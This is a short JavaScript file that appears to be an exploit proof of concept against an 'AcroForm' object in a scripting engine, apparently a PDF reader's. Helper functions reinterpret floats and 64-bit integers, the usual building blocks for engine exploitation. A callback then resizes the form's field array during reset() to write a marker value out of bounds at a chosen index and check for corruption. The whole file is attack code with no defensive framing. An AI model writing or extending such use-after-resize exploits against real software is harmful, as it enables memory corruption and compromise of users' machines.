const ab = new ArrayBuffer(8);
const f64 = new Float64Array(ab);
const u64 = new BigUint64Array(ab);

function ftoi(x) {
    f64[0] = x;
    return u64[0];
}

function itof(x) {
    u64[0] = x;
    return f64[0];
}

function hex(x) {
    return "0x" + x.toString(16).padStart(16, "0");
}

function test(write_idx) {
    let af = new AcroForm();

    for (let i = 0; i < 8; i++) {
        af.addField(i + 0.25);
    }

    try {
        af.reset(function(i, v) {
            if (i === 0) {
                af.resize(0x80);
            }

            if (i === write_idx) {
                print("[*] writing marker at idx", i);
                return itof(0x4141414100000000n + BigInt(i));
            }

            if (i === write_idx + 1) {
                throw "stop";
            }

            return v;
        });
    } catch (e) {
        print("[*] caught", e);
    }

    try {
        print("[*] count", af.fieldCount());
        print("[*] reset type", typeof af.reset);
        print("[*] getValue0", af.getValue(0));
    } catch (e) {
        print("[!] post error", e);
    }
}

let idx = Number(arguments[0] || "38");
test(idx);